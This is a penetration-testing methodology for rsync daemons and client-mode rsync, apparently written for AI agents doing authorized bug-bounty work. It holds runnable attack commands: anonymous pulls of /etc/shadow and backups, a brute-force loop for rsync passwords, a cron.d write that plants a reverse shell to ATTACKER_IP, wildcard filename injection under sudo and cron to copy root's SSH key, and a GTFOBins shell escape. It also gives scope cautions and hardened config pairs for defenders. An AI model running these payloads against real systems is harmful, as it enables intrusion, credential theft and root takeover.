---
technology: "rsync"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: 1.1
source: "evidence-grounded field methodology (enrichment pass 1, wave 2) + upstream-verified"
last-refresh: 2026-12-03
provenance: "evidence-grounded (7 attacking files, re-gate 2026-11-12: daemon-module/config/secrets/brute chain; anonymous module enum + read; no-auth read + cron.d write; module list -> EncFS crack; sudo-wildcard flag injection; cron-wildcard '-e' injection; client transfer) + upstream-verified (rsyncd.conf(5): list/auth users/secrets file/read only/uid semantics, 8-char password note; GTFOBins rsync -e escape; CVE-2014-9512 via NVD + Gentoo GLSA 201605-04 — just-sent symlink write, fixed 3.1.2) + supplement (2026-11-13) rewritten from HackTricks (src/network-services-pentesting/873-pentesting-rsync.md), CC BY-NC 4.0, accessed 2026-11-13 — CVE-2024-12084..12088/12747 and the 3.5.0/3.5.1 releases verified against rsync.samba.org/security.html and download.samba.org/pub/rsync/NEWS, rsync-ssl issue carries its verified CVE-2026-70454, daemon flags against rsyncd.conf(5). Enrichment to FastAPI standard (2026-12-03): re-verified against rsync.samba.org/security.html (3.5.0 = 33 issues dated 2026-08-13; full CVE-2026-53783..53803 + 70452..70464 list), download.samba.org/pub/rsync/NEWS (3.5.1 dated 2026-09-21 bumped protocol to 33; 3.5.2 dated 2026-11-04 added fixing CVE-2026-119741), rsyncd.conf(5) (read-only/chroot/munge-symlinks defaults), and NVD/Ubuntu USN-7206-1/Arch ASA-202501-1 for the 3.4.0 CVE CVSS scores. CORRECTION: the command/argument-injection daemon surface is CVE-2026-53790 ('Command / argument injection via unquoted peer- or host-controlled values'), not CVE-2026-53792 (which is 'receiver-supplied zero checksum block length') as the 2026-11-13 supplement stated; corrected below. Added: VULNERABLE/SECURE rsyncd.conf pairs, scope/noise discipline, current-year CVE quick table, coverage closeout, References trail. Companion overview: [[rsync|rsync]]."
---

# rsync bug bounty methodology

Target model: an rsync daemon on 873/tcp (custom ports happen — 8730 observed) or client-mode
rsync under sudo/cron. Daemon phases are anonymous unless a challenge appears. Authorization
assumed; module listing and reads are passive, writes are state-changing — flag before pushing.

## Where the money is (triage priority)

The whole daemon model reduces to one sentence: **every protection is opt-in.** `auth users`,
`hosts allow`, `list = false`, `read only` are all written by hand per module, so a bare
`[name]` section is anonymous, listed, read-only-only by default — and the misconfigurations
are the inverse of each default. Work the surfaces top-down; the first three are pre-auth and
passive, the write/injection lanes are state-changing (gate before firing).

| Priority | Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|---|
| 1 | Anonymous module read | module without `auth users` | yes | File exfil: configs, backups, keys — **High** |
| 2 | Config disclosure via exported /etc | any module mapping `/etc` | yes | Hidden modules + secrets path + ACL map — **High** |
| 3 | Authenticated/anonymous WRITE module | `read only = no` | varies | Arbitrary file write as module uid → RCE — **Critical** |
| 4 | sudo/cron rsync with wildcard | client mode on won box | n/a (post) | Argument injection → root — **Critical** |
| 5 | Secrets brute force (`RSYNC_PASSWORD`) | `auth users` module + known user | n/a (guessing) | Authenticated access — **High** |
| 6 | Module enumeration (`rsync target::`) | any daemon | yes | Directory inventory — **Info** (gateway to 1–3) |
| 7 | PROXY-header source spoof | `proxy protocol = true`, reachable range | yes | Bypass `hosts allow` IP ACLs (CVE-2026-53791) — **High** |
| 8 | Pull-side malicious-peer bugs | unpatched client (< 3.4.0 / < 3.5.2) pulling from your host | n/a | Client file read/write outside dest — **High** |
| 9 | Daemon memory bugs | rsync < 3.1.2 (symlink write) or < 3.5.x (heap/OOB) | n/a | Write/corruption — **High** (version-gated) |

Phase 0 builds the map; Phases 1–3 are where the daemon-side payouts come from; Phase 4 is the
post-exploit privesc lane; Phase 5 is rare and version-gated. Work them in order on a fresh target.
Every step below ends with the **evidence to capture** — in a bounty the report is the product, and
"anonymous read of X" needs the request, the response, and the exact bytes exfiltrated, nothing more.

## Phase 0 — Confirm and enumerate modules

**Precondition:** a reachable TCP port speaking the rsync daemon protocol — 873/tcp by default,
but custom ports happen (8730 observed). SSH-transport rsync (`rsync -e ssh`) is *not* this surface
(see the SSH-mode confusion check).

```bash
nmap -p 873 -sV 198.51.100.30          # "873/tcp open rsync?" is a common nmap guess — confirm:
nc -n 198.51.100.30 873               # banner: "@RSYNCD: <version>" on connect
rsync -av --list-only rsync://198.51.100.30/    # anonymous module listing (observed form)
rsync 198.51.100.30::                  # equivalent colon form — same listing
# nmap script route:
nmap -p 873 --script rsync-list-modules 198.51.100.30
```

**Expected output** of a successful listing is one module per line, name then (optional) comment:

```
backups        Nightly backups
src
```

**Decision point** — read the listing as a taxonomy, because an empty or partial result is itself
information. Distinguish the four responses while probing names (this governs guessing strategy):

- `@ERROR: Unknown module 'x'` → the name does not exist; move on.
- an `@RSYNCD: AUTHREQD <challenge>` line → the module **exists and needs credentials** (Phase 2 / 5).
- a host-ACL rejection (`@ERROR: access denied … from <ip>`) → module exists, `hosts allow`/`deny`
  gates your source IP.
- an empty-but-successful listing → `list = false` on every module, or your IP is denied; per
  rsyncd.conf(5) a denied/hidden module makes "the daemon … pretend the module does not exist," but
  **the name still resolves if you know it**. Guess the common set: `etc`, `src`, `backups`, `home`,
  `www`, `share`, `data`, `conf`, `pub`, `ftp`, plus any hostname/username tokens you already hold.

```bash
# name-guessing loop (low volume — one request per candidate, read the response class)
for m in etc src backups home www share data conf pub ftp; do
  printf '%s: ' "$m"; rsync -q --list-only "rsync://198.51.100.30/$m/" 2>&1 | head -1
done
```

metasploit's `auxiliary/scanner/rsync/modules_list` is the framework-side enumerator next to nmap's
`rsync-list-modules`; both do what the manual `::` form does — prefer the manual form for tight
single-request evidence.

**Evidence to capture:** the `@RSYNCD:` banner line (protocol version — *not* package version, see
Phase 5), the raw module listing, and for each guessed name the response class above. That table is
your attack-surface map and belongs verbatim in the report's recon section.

## Phase 1 — Anonymous read (the main observed foothold)

**Precondition:** a module from Phase 0 that lists or resolves without an `AUTHREQD` challenge —
i.e. no `auth users` line. **Always `--list-only` before you pull**: browse the tree, then fetch
only the specific files the proof needs. Recursively mirroring a whole module is both noisy and an
over-collection problem in a bounty (see scope discipline).

```bash
rsync -av --list-only rsync://198.51.100.30/backups   # browse before pulling
rsync -av --list-only rsync://198.51.100.30/backups/   # one level deeper; map before fetching
rsync -av rsync://198.51.100.30/backups/jenkins.tar.gz .   # observed: tarball -> service creds
rsync -a rsync://backup.corp.internal:873/src/etc/shadow ./loot    # observed: no-auth /src
```

**Decision point** — priority targets inside any readable module, in order:

1. `/etc` at any depth → pull `/etc/rsyncd.conf` first (Phase 2 — the config is the map); then
   `passwd`, and `shadow` *if a privileged uid serves the module* (an unprivileged `nobody` daemon
   cannot read it — a `Permission denied` on shadow tells you the module uid, itself useful).
2. Backup archives → service configs and secrets (an observed `jenkins.tar.gz` yielded service
   creds; EncFS-encrypted backup modules → `encfs2john` + John, Appendix).
3. App source → `.env`, `config.php`, `settings.py`, `wp-config.php`, CI tokens.
4. Key material → `id_rsa`, `.kube/config`, cloud credential files, anything matching a secrets shape.

**Evidence to capture:** the `--list-only` output proving the file was anonymously reachable, the
single `rsync` pull command, and the minimum excerpt proving sensitivity (one credential line, a key
header — never the whole secret store). Record the module uid signal (what you *could* and *could
not* read). Severity is **High**; frame impact as exactly what was exfiltrable (configs/keys), not
"a directory was listable."

## Phase 2 — Config disclosure → hidden modules and secrets (observed chain)

```bash
rsync -a rsync://198.51.100.30/etc/rsyncd.conf .
# mine: every [module] name (list = false modules are hidden from Phase 0 but live here),
#       path mappings, uid (write runs as this user), read only = no (write lane),
#       auth users (who exists), secrets file = /etc/rsyncd.secrets (where passwords live)
```

Observed specifics worth copying: one readable config revealed a hidden per-user module
(`read only = no`, `uid = <user>`, `auth users = <user>`, `secrets file = /etc/rsyncd.secrets`); the
secrets file itself was access-denied, but its **13-byte size** was visible through the module
listing — `<user>:` + newline = 5 bytes, so an 8-character password. That sized a wordlist:

```bash
grep -E '^.{8}$' /usr/share/wordlists/rockyou.txt > wl8
for pass in $(cat wl8); do
  RSYNC_PASSWORD="$pass" rsync -q rsync://roy@198.51.100.30:8730/home_roy 2>/dev/null \
    && { echo "PASSWORD: $pass"; break; }
done
```

The man page's own 8-char client limitation note makes short-password secrets files the norm —
"many operating systems limit the length of passwords that can be typed at the client end, so you
may find that passwords longer than 8 characters don't work" (rsyncd.conf(5), `secrets file`), so
brute is usually cheap. (`--password-file` works identically for scripted loops — a file readable
only by you, one password per line.)

**Decision point** — a config read is a finding on its own *and* a pivot. Mine it for: every
`[module]` name (hidden `list = false` modules are the prize), each `path` (where writes land),
`uid`/`gid` (what writes run as — `uid = root` is the jackpot), `read only = no` (write lanes),
`auth users` + `secrets file` (who exists, where the passwords are), and the extended keys below
(hooks, proxy trust, confinement). Also grab the **live** config, not just `/etc/rsyncd.conf`:
distro systemd/socket units often pass `--config /path/to/other.conf`, so read the unit and process
line (`ps`, the socket unit) to confirm which file is authoritative.

**Evidence to capture:** the `rsyncd.conf` content (redact real secrets paths' *contents*, keep the
structure), the specific lines proving each downstream claim (the hidden module stanza, the
`read only = no`, the secrets-file side-channel size), and the derived attack path. Config
disclosure is **High on its own** when it yields hidden modules or a secrets path.

## Phase 3 — Write modules → arbitrary file write → RCE

**Precondition:** a module with `read only = no` (confirm from the Phase 2 config read, or empirically
with a benign probe below). **This phase is state-changing — gate it.** A push writes to the target
filesystem; in a bounty, writing a cron/authorized_keys file is a destructive, potentially
code-executing action. Get explicit written authorization for the write, prove it with the most
inert artifact possible, and clean up. The non-destructive proof of a write primitive is a single
timestamped marker file in a path that executes nothing:

```bash
# SAFE proof-of-write: a harmless marker, then read it back, then delete it
echo "authorized-write-test $(date -u +%FT%TZ)" > poc.txt
rsync -av poc.txt rsync://198.51.100.30/EXAMPLE-MODULE/poc.txt      # write
rsync -av rsync://198.51.100.30/EXAMPLE-MODULE/poc.txt ./poc-back   # confirm it landed
rsync -av --remove-source-files /dev/null rsync://.../EXAMPLE-MODULE/poc.txt 2>/dev/null \
  || echo "note cleanup path in report"                            # remove / request removal
```

When the write primitive is confirmed and RCE is in scope, the push lane is a file-write primitive
**as the module's uid** (from Phase 2 — `uid = root` makes every path below root-owned):

```bash
# observed: root-owned /src served with write — plant a cron file:
echo '* * * * * root bash -c "bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1"' > clean
rsync -avp clean rsync://198.51.100.30:873/src/etc/cron.d/clean
```

Push targets ranked by the module uid: as **root** — `/etc/cron.d/*` (root cron),
`/etc/ld.so.preload`, `/root/.ssh/authorized_keys`, a config file whose parser runs privileged
(replace, don't append); as a **service/user uid** — that user's `~/.ssh/authorized_keys`, their
app config/restart paths. Also read what write can *replace* (overwrite a script the scheduler
already runs) rather than only what it can *add*.

**Confinement caveat (verify before claiming traversal):** on a writable module, `munge symlinks`
defaults **on** for non-chroot modules and sanitises incoming symlinks (leading `/` dropped, leading
`..` removed) even when off on a sub-directory module, so a naive `../../etc/...` push is normally
neutered — the arbitrary-write impact comes from the module `path` *already* mapping into a
dangerous tree (the observed `/src` → `/etc/cron.d`), not from escaping the module. To test the
confinement itself, use the symlink check later in this file.

**Evidence to capture:** the benign marker round-trip proving write, the uid it lands as (file owner
after write, or the Phase 2 config line), and — only if RCE is authorized and demonstrated — the
payload file, the callback proof, and the cleanup confirmation. Severity **Critical**; the report
must name the uid and include cleanup steps.

## Phase 4 — Client-mode rsync on a won box (sudo/cron wildcard injection)

**Precondition:** a foothold on a Linux box where rsync runs with elevated privilege and a
**shell wildcard** in the path — found in `sudo -l` output, `/etc/sudoers`/`/etc/sudoers.d/*`,
root crontab (`/etc/crontab`, `/etc/cron.d/*`, `/var/spool/cron/*`), or systemd timer units.
The vulnerable ingredient is `*` or `$(...)`-expanded paths in a command you can drop files next to.

```bash
sudo -l 2>/dev/null | grep -i rsync            # NOPASSWD rsync?
grep -rn rsync /etc/cron* /var/spool/cron 2>/dev/null   # scheduled rsync with a wildcard?
```

Two identical observed shapes, both argument injection through filenames the wildcard expands:

```bash
# (a) sudo NOPASSWD rsync with a wildcard in sudoers (observed):
#   sudo rsync -a --exclude=.hg '/home/dev/app-production/*' /opt/app/
# a file literally named  -p --chmod=Du=rwx,...  injects flags:
sudo /usr/bin/rsync -a --exclude=.hg /home/dev/app-production/ \
  -p --chmod=Du=rwx,Dg=rx,Do=rx,Fu=rw,Fg=r,Fo=r /root/.ssh/id_rsa /opt/app/
cat /opt/app/id_rsa      # -> root SSH key
# (b) root cron running rsync with * (observed): create the payload filename
touch -- '/backups/-e bash shell.sh'      # cron expands: rsync ... -e bash shell.sh
```

Full command-line control (no fixed sudoers args) is simpler — GTFOBins' escape:
`rsync -e '/bin/sh -c "/bin/sh 0<&2 1>&2"' x:x` (sudo/SUID variants noted there). One observed sudo chain shows the
caveat: when sudoers pins the args, `-e` remote-shell injection is rejected ("Unexpected remote
arg") but flag-injection filenames still work — enumerate which flags help (`--chmod`, `--perms`,
`--server` paths) rather than forcing the shell one.

**Decision point** — triage by how much of the command line you control:
- full control (`sudo rsync <your args>`) → GTFOBins `-e` escape, direct shell as the target uid.
- fixed args + a wildcard source → **argument injection via filename**: create a file whose *name* is
  a flag (`-e …`, `--rsync-path=…`, `--chmod=…`), the wildcard expands it into rsync's argv.
- fixed args, no wildcard, but a writable source/dest/filter/log path (or a writable parent dir) →
  **TOCTOU / symlink class**: swap a file for a symlink between the scheduler's check and its use, so
  the privileged job reads/writes/executes what you point it at (same family, filesystem object
  instead of a filename flag).

**Evidence to capture:** the exact `sudoers`/cron/timer line (quoted), the filename or symlink you
planted, the command rsync actually ran (from a wrapper or process trace if available), and the
resulting privileged artifact (the copied `/root/.ssh/id_rsa`, the shell). Severity **Critical**
(privesc to the job's uid, usually root). Clean up planted filenames/symlinks.

## Phase 5 — Daemon memory bugs (rare, version-gated)

CVE-2014-9512 (fixed 3.1.2): a malicious **sender** could write outside the destination path via
a just-sent symlink — relevant when you control a client feeding a trusted puller, or box-to-box
sync where you own one side. The `@RSYNCD:` banner carries the daemon **protocol** version (31 spans releases 3.1.0+), not the package version — it cannot gate package CVEs; get the package version from the OS layer (package manager, leaks, foothold) before claiming a version-gated bug. Prefer the config lanes above — they pay far more often.

## Config pairs — rsyncd.conf failure modes (VULNERABLE vs SECURE)

rsync has no application code to audit on the target; its "code-level" failure modes live in
`rsyncd.conf` stanzas. Each pair below is what you hope to read in a config disclosure (left) versus
the hardening you recommend (right). Defaults per rsyncd.conf(5): modules are **read-only**,
**listable**, and **anonymous** unless the admin says otherwise, and the super-user daemon drops
transfers to `nobody` unless `uid` overrides it.

**Anonymous read of a sensitive tree**

```ini
# VULNERABLE — no auth, maps a secrets-bearing tree, world-readable uid
[backups]
    path = /srv/backups          # contains jenkins.tar.gz, .env, keys
    read only = yes
    # (no auth users, no hosts allow, list defaults on)

# SECURE — authenticated, IP-scoped, hidden, least-privilege uid
[backups]
    path = /srv/backups
    read only = yes
    auth users = backup-svc
    secrets file = /etc/rsyncd.secrets   # 0600, root-owned, long password
    hosts allow = 198.51.100.10
    list = false
    uid = backup-ro
```

**Write module with a privileged uid (the RCE lane)**

```ini
# VULNERABLE — writable, runs as root, maps into a tree that executes files
[src]
    path = /                     # or /etc — anything that reaches cron.d/ld.so.preload
    read only = no
    uid = root

# SECURE — writes confined to a dedicated spool, non-privileged uid, chrooted
[incoming]
    path = /srv/incoming
    read only = no
    uid = rsync-drop
    gid = rsync-drop
    use chroot = yes             # confine to path; munge symlinks stays on by default off-chroot
    refuse options = e            # reject remote-shell option smuggling
```

**Config file itself exported (the map to everything else)**

```ini
# VULNERABLE — an anonymous module whose path includes /etc discloses this whole file
[etc]
    path = /etc                  # -> rsyncd.conf, rsyncd.secrets size, passwd, every module name

# SECURE — never export /etc (or any config/secret dir); if a config dir must ship,
# scope the module to the exact sub-path and authenticate it.
```

**Source-ACL trust that is spoofable / fails open**

```ini
# VULNERABLE — IP ACL + PROXY trust an attacker can forge or that fails open
[data]
    hosts allow = 198.51.100.0/24
    proxy protocol = true        # if the "trusted" proxy range is reachable, prepend a header
                                 # and spoof source IP (CVE-2026-53791)
    # hosts deny by hostname also fails OPEN if the name won't resolve (CVE-2026-70452)

# SECURE — bind the daemon to a management interface, use literal IPs in hosts allow,
# enable proxy protocol only when nothing but the proxy can reach the port, patch >= 3.5.2
```

## Scope and noise discipline (what NOT to do at volume)

rsync is quiet to probe and loud to abuse. Keep every action single-request and evidence-sized:

- **Do not recursively mirror whole modules.** `--list-only` to map, then pull the specific proof
  files. A full `rsync -a module/ .` can be gigabytes, trips volume alerting, and over-collects data
  you then have to justify holding.
- **Do not run a large brute-force against `auth users`.** The daemon answers challenge-response
  with no lockout by default, so a flood is tempting — don't. Use the secrets-file size side-channel
  to size a *targeted* list (Phase 2), try a handful, and report "no rate limit on the auth handshake"
  as an amplifier rather than exhausting a wordlist. (CVE-2026-70464 is an *unauthenticated*
  handshake DoS — never reproduce a DoS against production; note the version instead.)
- **Do not trigger the resource-exhaustion CVEs on a live target.** The 3.5.0 set includes several
  worker/CPU/memory exhaustion bugs (Zstd worker exhaustion, quadratic `hash_search`, `--max-alloc=0`).
  Confirm the version and report; do not fire the payload.
- **Do not write to production modules.** Prove a write primitive with one inert marker on an
  explicitly authorized module, then clean it up (Phase 3). Cron/authorized_keys pushes are for an
  authorized RCE demonstration only.
- **Do not port-scan or pivot into the internal network** off a daemon foothold beyond the engagement
  scope. An anonymous read is the finding; lateral movement needs its own authorization.

## SSH-mode confusion check (scope hygiene)

`rsync -e ssh host:path` runs no daemon — there is no 873 surface, no modules, no secrets file.
If that's all a box runs, the finding belongs to the ssh unit (key/auth abuse), not here. Only
`rsync://` URLs, `host::` forms, or a listening daemon are this surface.

## Reporting notes

- Anonymous read: High — enumerate exactly what was exfiltrable; configs/keys as impact.
- Config disclosure: High on its own when it yields hidden modules or secrets paths (observed).
- Write module: Critical with the pushed-file proof and the uid it lands as; include cleanup.
- sudo/cron wildcard: Critical privesc; quote the sudoers/cron line and the injected filename.
- PROXY/ACL/auth-parsing config bugs (CVE-2026-53791/70452/70463): High — quote the config line and
  the spoofed/bypassed request; these are config-shaped, patched in 3.5.0.
- Remediation framing: `auth users` + `secrets file` with long-enough passwords (accepting the 8-char
  client limit — prefer SSH mode where secrecy matters), `read only` default, `list = false` plus
  `hosts allow` narrowed to literal IPs, never map `/etc`, `use chroot = yes` + `refuse options`, no
  wildcards or attacker-writable paths in privileged rsync command lines, and **rsync ≥ 3.5.2** for
  the symlink/path-confinement, memory-corruption, PROXY-spoof, and ACL-fail-open classes.

## Appendix — Tool map

- **nmap** (`-p 873 -sV`, rsync-list-modules) — Phase 0.
- **rsync** (client: `--list-only`, `rsync://`, `::`, `-a`, RSYNC_PASSWORD, --password-file) — Phases 0-3.
- **nc** — banner grab (`@RSYNCD:`) — Phase 0.
- **rockyou / wordlist tooling** — secrets brute sizing — Phase 2.
- **encfs2john + John** — EncFS-encrypted backup modules after exfil — Phase 1 follow-on.
- Tools vault companions by name: nmap, netcat, rsync, john, seclists.

CVE index: CVE-2014-9512 (rsync < 3.1.2 — write outside destination via just-sent symlink,
NVD + GLSA 201605-04, fixed 3.1.2). CVE-2014-8242 rides the same GLSA (multiple vulns, 3.1.2
boundary) — verify per-target before claiming either.

## Supplement (2026-11-13): the 2025/2026 security releases, banner semantics, and config surfaces beyond the basics

Rewritten from HackTricks (src/network-services-pentesting/873-pentesting-rsync.md), CC BY-NC 4.0, accessed 2026-11-13; every CVE number, release date, and version gate below verified against rsync.samba.org/security.html and the official NEWS file before writing.

### The modern CVE record (the page above stopped at 2014)

**rsync 3.4.0 (14 January 2025)** fixed six issues, all in the malicious-peer class, affecting 3.3.0 and earlier:

| CVE | Primitive (per the upstream advisory) |
|---|---|
| CVE-2024-12084 | heap buffer overflow in the daemon's checksum handling |
| CVE-2024-12085 | information leak from uninitialised stack memory during checksum comparison |
| CVE-2024-12086 | malicious **server** enumerates and reads arbitrary files from a pulling **client** |
| CVE-2024-12087 | malicious server writes outside the destination using `--inc-recursive` |
| CVE-2024-12088 | `--safe-links` failed to verify symlink targets containing other symlinks — path-traversal write |
| CVE-2024-12747 | symlink race in the sender when handling regular files |

**rsync 3.5.0 (13 August 2026)** fixed **33** further issues from a focused audit of path handling and the daemon protocol plus a daemon-protocol fuzzing pass — spanning path confinement, daemon argument parsing, `rrsync`, access control, resource exhaustion, and helper/hook handling. The command/argument-injection member of that set is **CVE-2026-53790** ("Command / argument injection via unquoted peer- or host-controlled values" — the daemon reaching a shell with values an untrusted peer or host controls). *(Correction: the 2026-11-13 draft labelled this CVE-2026-53792; per rsync.samba.org/security.html, CVE-2026-53792 is instead "receiver-supplied zero checksum block length drives sender matching negative." The exec-hook/`%RSYNC_*%`-expansion framing was from secondary material and is not in the upstream advisory text; the verified primitive is 53790's unquoted peer/host-controlled substitution.)* **3.5.1 (21 September 2026)** bumped the protocol number to **33** and repaired path-handling regressions from 3.5.0; **3.5.2 (4 November 2026)** fixed CVE-2026-119741 (bounded strong-checksum work when a malicious receiver supplies weak checksums colliding across consecutive rolling windows) and per the upstream page "fixes every issue listed on [the security] page." All releases through 3.4.4 are affected by the 3.5.0 set except where an individual advisory narrows the range. For version gating this changes the practical rule: **a pull is not a passive operation** — the sender controls file lists, symlinks, checksums, and protocol messages the receiving client parses, so "we only pull from that server" is itself the vulnerable position on an unpatched client (CVE-2024-12086/12087 are exactly this shape). Prefer the vendor-patched build and verify backports; a bare upstream version string is not the patch state.

### Banner semantics correction (affects Phase 5's gating advice)

`@RSYNCD: 31.0` is the **daemon protocol version**, not the package version — protocol 31 is spoken by every release from 3.1.0 onward, so the banner cannot distinguish 3.1.0 from 3.1.2 (the CVE-2014-9512 boundary), let alone a 3.2.x/3.3.x daemon against the 2025 CVEs. Where a file read or shell exists, get the real thing (`rsync --version` locally or over SSH) or check the distribution's package changelog; report memory-corruption findings only with the package version verified.

### Extended post-exploit config mining (Phase 2's key list, completed)

`rsyncd.conf` options that turn a config read into new attack surface, beyond the path/read-only/auth/secrets keys above:

- `pre-xfer exec` / `post-xfer exec` — per-transfer hooks running as the daemon; note any controllable substitution (user-supplied module/request values reaching a shell line).
- `proxy protocol` / `proxy protocol hosts` — trust of a PROXY-protocol header: if the "trusted proxy" range is reachable, source-IP ACLs are spoofable by prepending a header.
- `name converter` — an external program invoked to resolve names for logging; a controlled path is execution as the daemon.
- `refuse options`, `munge symlinks`, `insecure links`, `use chroot` — the confinement knobs; `munge symlinks` defaults to on where a plain chroot doesn't already confine, so `insecure links = yes` or a disabled munge is a deliberate (or legacy) relaxation.
- `RSYNC_CONNECT_PROG` (client side) and `rsync-ssl` — alternative transports with their own injection/authentication history (below).

Also grab the systemd/socket unit and process line: distro units select a non-default config file (`-config`/`--config`), so `/etc/rsyncd.conf` may not be the live policy.

### Two more client-side surfaces

- **`rsync-ssl` was not authentication**: before the 3.5.0 fixes (CVE-2026-70454), `rsync-ssl` in stunnel mode established an **unauthenticated** TLS connection — no CA verification, no hostname binding — so an active on-path attacker could impersonate the rsync server; the openssl backend had a matching hostname gap in 3.2.0–3.2.3. A deployment pointing at `rsync-ssl` is not necessarily talking to the real server.
- **Privileged scheduled rsync = TOCTOU fuel**: where root cron/systemd runs rsync with any of its source path, destination, filter files, log/batch files, or their parent directories writable by another user, symlink/race primitives can redirect what the privileged job reads, writes, or executes. Same class as Phase 4's wildcard injections, but the malicious object is a filesystem entry instead of a filename flag.

### Symlink confinement check on an authorized writable module

On an explicitly authorized test module (never production — it leaves attacker content), upload a symlink pointing above the module root and pull it back with link-following:

```bash
mkdir /tmp/rsync-link-test && cd /tmp/rsync-link-test
ln -s ../../../../etc/hostname escape
rsync -av escape rsync://198.51.100.30/EXAMPLE-MODULE/escape
rsync -avL rsync://198.51.100.30/EXAMPLE-MODULE/escape ./outside-proof   # -L follows the link
```

A safe setup returns the symlink as-is, rejects it, or stores a munged target; content from outside the module path is a confinement failure. Distinguish the response taxonomy while enumerating hidden modules: `@ERROR: Unknown module` (wrong name), an `AUTHREQD` challenge (module exists, creds needed), a host-ACL rejection, and an empty-but-successful listing all mean different things for guessing strategy. metasploit's `auxiliary/scanner/rsync/modules_list` is the framework-side module enumerator next to nmap's rsync-list-modules.

## Verified CVE quick table (current-year weighted)

All verified against rsync.samba.org/security.html and download.samba.org/pub/rsync/NEWS on
2026-12-03. The package version gates every row — the `@RSYNCD:` banner is the **protocol** number
(33 since 3.5.1), not the package version, so confirm the real version from a file read, shell, or
distro changelog before claiming any of these. **Omit a row you cannot version-confirm on the target.**
The 2026 (3.5.0/3.5.2) rows are the live technique-defining set; the 2024 and 2014 rows are context.

| CVE | Gate / fixed-in | Primitive (operator view) | Weight |
|---|---|---|---|
| CVE-2026-53791 | ≤ 3.4.4 daemon, `proxy protocol = true` / **3.5.0** | **CRITICAL** — PROXY-header source spoof: a direct client forges the daemon's source address, bypassing `hosts allow` IP ACLs | Live config-adjacent technique |
| CVE-2026-53790 | ≤ 3.4.4 daemon / **3.5.0** | Command/argument injection via unquoted peer- or host-controlled values reaching a shell (hooks/name-converter paths) | Live — read config for hook/converter use |
| CVE-2026-70452 | ≤ 3.4.4 daemon with `hosts deny` by **hostname** / **3.5.0** | `hosts deny` fails **OPEN** when a configured hostname will not resolve — the host it meant to block is admitted | Live — IP-ACL trust |
| CVE-2026-70463 | ≤ 3.4.4 daemon / **3.5.0** | `auth users` ignores documented comma-only parsing and silently skips a deny/read-only rule — rule-bypass auth | Live — auth logic |
| CVE-2026-70454 | `rsync-ssl` ≤ 3.4.x, openssl backend 3.2.0–3.2.3 / **3.5.0** | **MEDIUM** — `rsync-ssl`/stunnel mode is unauthenticated TLS (no CA verify, no hostname binding) → on-path MITM/impersonation | Live — client-side transport |
| CVE-2026-70456 / -70458 / -70461 | ≤ 3.4.4 / **3.5.0** | Remote out-of-bounds heap writes (`read_args` maxargs boundary, FLAG_HLINKED without `-H`, `add_implied_include`) | Memory-corruption, version-gated |
| CVE-2026-70464 | ≤ 3.4.4 daemon / **3.5.0** | Unauthenticated pre-transfer handshake DoS locks out a module — **do not reproduce on production** | DoS — report, don't fire |
| CVE-2026-119741 | ≤ 3.5.1 / **3.5.2** (4 Nov 2026) | Malicious receiver supplies weak checksums colliding across rolling windows → unbounded strong-checksum CPU | Live — newest; patch floor is 3.5.2 |
| CVE-2024-12084 | ≤ 3.3.0 (also ≥ 3.2.7) / **3.4.0** | **CVSS 9.8** heap overflow in checksum length handling; chains with 12085 for RCE on a client running a daemon | 2025 context — one line |
| CVE-2024-12086/12087/12088 | ≤ 3.3.0 / **3.4.0** | Malicious **server** reads client files (12086), writes outside dest via `--inc-recursive` (12087), `--safe-links` bypass (12088) — the "pull is not passive" class | 2025 context |
| CVE-2024-12747 | ≤ 3.3.0 / **3.4.0** | Sender symlink race on regular files → info leak | 2025 context |
| CVE-2014-9512 | < 3.1.2 / **3.1.2** | Malicious sender writes outside destination via a just-sent symlink (NVD + GLSA 201605-04) | Legacy context |

Patch floor to recommend in any remediation: **rsync ≥ 3.5.2**. Config lanes (Phases 1–4) pay far
more often than any memory bug — prefer them; reach for this table when the target version is old
*and* confirmed, or when you need the right CVE number for a config-level finding (the PROXY, ACL,
and auth-parsing rows are config-shaped, not memory-shaped).

## Coverage closeout — falsifiable claims

Know when you are done, and defend it as claims you actively tried to *disprove* — a lane you
attacked and could not break is evidence; a ticked box is not. For each, record the method, the
exact request/response, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The daemon serves a module anonymously | every module returns `AUTHREQD` or a host-ACL rejection with no credentials (Phase 0/1) |
| An anonymous module discloses sensitive files | every readable module's tree holds nothing sensitive; `/etc`/secrets dirs are not mapped (Phase 1/2) |
| The config file is reachable through any module | no module `path` includes a config/secret dir; `rsyncd.conf`/`rsyncd.secrets` cannot be pulled (Phase 2) |
| A module accepts writes | every `read only = no` probe is rejected, or no such module exists; the benign marker never lands (Phase 3) |
| A writable module escapes its path | symlink/`..` pushes are munged, rejected, or stored verbatim; nothing outside the module `path` is reachable (confinement check) |
| Source-IP ACLs are spoofable | `proxy protocol` is off (or only the proxy can reach the port) and `hosts deny` uses literal IPs, not fail-open hostnames (Phase 0, CVE-2026-53791/70452) |
| A short secrets-file password is guessable | the size side-channel is unavailable, or a *small, targeted* list does not hit — never a flood (Phase 2) |
| A privileged client-side rsync is injectable | no `sudo`/cron/timer rsync with a wildcard or attacker-writable path exists (Phase 4) |
| The daemon runs a version-gated vulnerable build | the **package** version (not the banner) is ≥ 3.5.2, or the specific CVE's range excludes it (Phase 5, CVE table) |

The one claim you usually cannot close from outside: the real **package** version when no file read
or shell exists — the banner gives only the protocol number. Name that as a residual (version
unconfirmed) rather than asserting or denying a memory-corruption CVE.

## References

Verification trail — URLs actually consulted for this enrichment (2026-12-03):

- rsync security advisories (3.5.0 = 33 issues, 2026-08-13; CVE-2026-53783..53803, 70452..70464; rsync-ssl CVE-2026-70454; 3.5.2 CVE-2026-119741) — https://rsync.samba.org/security.html
- rsync NEWS (3.5.2 dated 2026-11-04; 3.5.1 dated 2026-09-21, "protocol number was changed to 33"; 3.5.0 dated 2026-08-13) — https://download.samba.org/pub/rsync/NEWS
- rsyncd.conf(5) man page (read-only/list/auth users/secrets file/uid/use chroot/munge symlinks/proxy protocol/name converter semantics, 8-char password note) — https://download.samba.org/pub/rsync/rsyncd.conf.5
- rsync-ssl advisory (CVE-2026-70454) — https://github.com/RsyncProject/rsync/security/advisories/GHSA-3c3x-ww2w-5r5p
- Ubuntu security notice USN-7206-1 (3.4.0 CVE set) — https://ubuntu.com/security/notices/USN-7206-1
- Ubuntu/Canonical analysis of the 3.4.0 CVEs (CVSS, chain 12084+12085) — https://ubuntu.com/blog/rsync-remote-code-execution
